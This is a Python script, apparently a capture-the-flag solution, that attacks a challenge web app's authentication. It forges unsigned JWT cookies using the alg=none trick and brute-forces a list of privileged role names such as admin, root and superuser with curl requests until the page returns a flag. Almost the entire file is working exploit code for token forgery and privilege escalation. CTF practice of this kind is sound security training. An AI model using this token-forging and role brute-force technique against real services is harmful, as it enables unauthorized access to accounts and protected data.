#!/usr/bin/env python3
"""Brute force role values with alg=none confirmed working."""
import base64, json, subprocess, sys

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-f50b12dac0fe793c.tjc.tf'

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

def make_token(payload, header={'alg':'none','typ':'JWT'}):
    return f"{b64url(header)}.{b64url(payload)}."

base = {"iss":"paper-trail-office","aud":"paper-trail-visitors",
        "sub":"67181ec5e2442dee","name":"Alex",
        "iat":1779007434,"nbf":1779007434,"exp":1799999999}

def try_role(role, path='/drawer'):
    p = dict(base); p['role'] = role
    token = make_token(p)
    r = subprocess.run(['curl', '-sL', f'{URL}{path}', '-A', 'Mozilla/5.0',
                        '-b', f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=10)
    body = r.stdout
    short = body[body.find('<p class="denied">'):body.find('</p>')+4] if 'denied' in body else \
            body[body.find('panel'):body.find('panel')+600] if 'panel' in body else body[:200]
    flag_found = 'tjctf{' in body
    return flag_found, short.strip().replace('\n', ' ')[:200]

ROLES = ['admin', 'administrator', 'staff', 'clerk', 'auditor', 'archivist', 'owner',
         'root', 'manager', 'supervisor', 'vault', 'vault-keeper', 'keeper', 'guard',
         'security', 'recordsmith', 'archivist', 'librarian', 'records-officer',
         'clerk-supervisor', 'office-manager', 'sublevel-officer', 'front-desk',
         'paper-trail-admin', 'developer', 'dev', 'sysadmin', 'sudo', 'superuser',
         'janitor', 'maintenance', 'cleaner', 'desk-clerk', 'lead-clerk',
         'master', 'overseer', 'foreman', 'curator', 'recordkeeper',
         'visitor-plus', 'verified', 'employee', 'worker', 'inspector',
         '*', 'all', 'any', 'true', '1', 'super', 'badge-holder',
         'admin-visitor', 'visitor-admin']

for r in ROLES:
    flag, snippet = try_role(r)
    if flag:
        print(f'  *** {r}: FLAG! ***')
        print(snippet)
        break
    elif 'drawer stays shut' not in snippet and 'panel' in snippet:
        print(f'  ! {r}: DIFFERENT! {snippet[:250]}')
    else:
        pass  # silent for normal denial
print('done')
